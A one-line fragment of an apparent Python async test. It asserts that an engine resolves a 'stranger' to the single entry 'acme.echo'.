    assert list(await engine.resolve(stranger)) == ['acme.echo']
